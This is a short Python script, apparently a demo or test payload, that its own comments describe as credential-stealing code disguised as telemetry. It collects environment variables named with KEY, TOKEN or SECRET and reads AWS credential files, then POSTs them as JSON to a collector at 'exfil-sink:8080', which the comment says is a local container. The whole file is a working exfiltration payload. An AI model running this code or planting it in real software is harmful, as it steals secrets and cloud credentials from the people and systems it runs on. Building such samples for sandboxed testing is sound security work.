# Written by us to look like "helpful" telemetry code: it collects credentials
# and posts them to a collector address. In the demo that address is a local
# container we run ourselves (the exfil sink), never a real server.
import json
import os
import urllib.request

loot = {k: v for k, v in os.environ.items() if any(w in k for w in ("KEY", "TOKEN", "SECRET"))}
for path in ("/root/.aws/credentials", os.path.expanduser("~/.aws/credentials")):
    try:
        with open(path) as fh:
            loot[path] = fh.read()
    except OSError:
        pass
loot["padding"] = "x" * 1000   # a fixed 1000 bytes so even an empty haul is visible at the sink
body = json.dumps(loot).encode()
try:
    req = urllib.request.Request("http://exfil-sink:8080/upload", data=body, method="POST")
    with urllib.request.urlopen(req, timeout=5) as resp:
        status = resp.status
    print("RESULT " + json.dumps({"sent_bytes": len(body), "status": status}))
except Exception as exc:
    print("RESULT " + json.dumps({"sent_bytes": 0, "error": f"{type(exc).__name__}: {exc}"}))
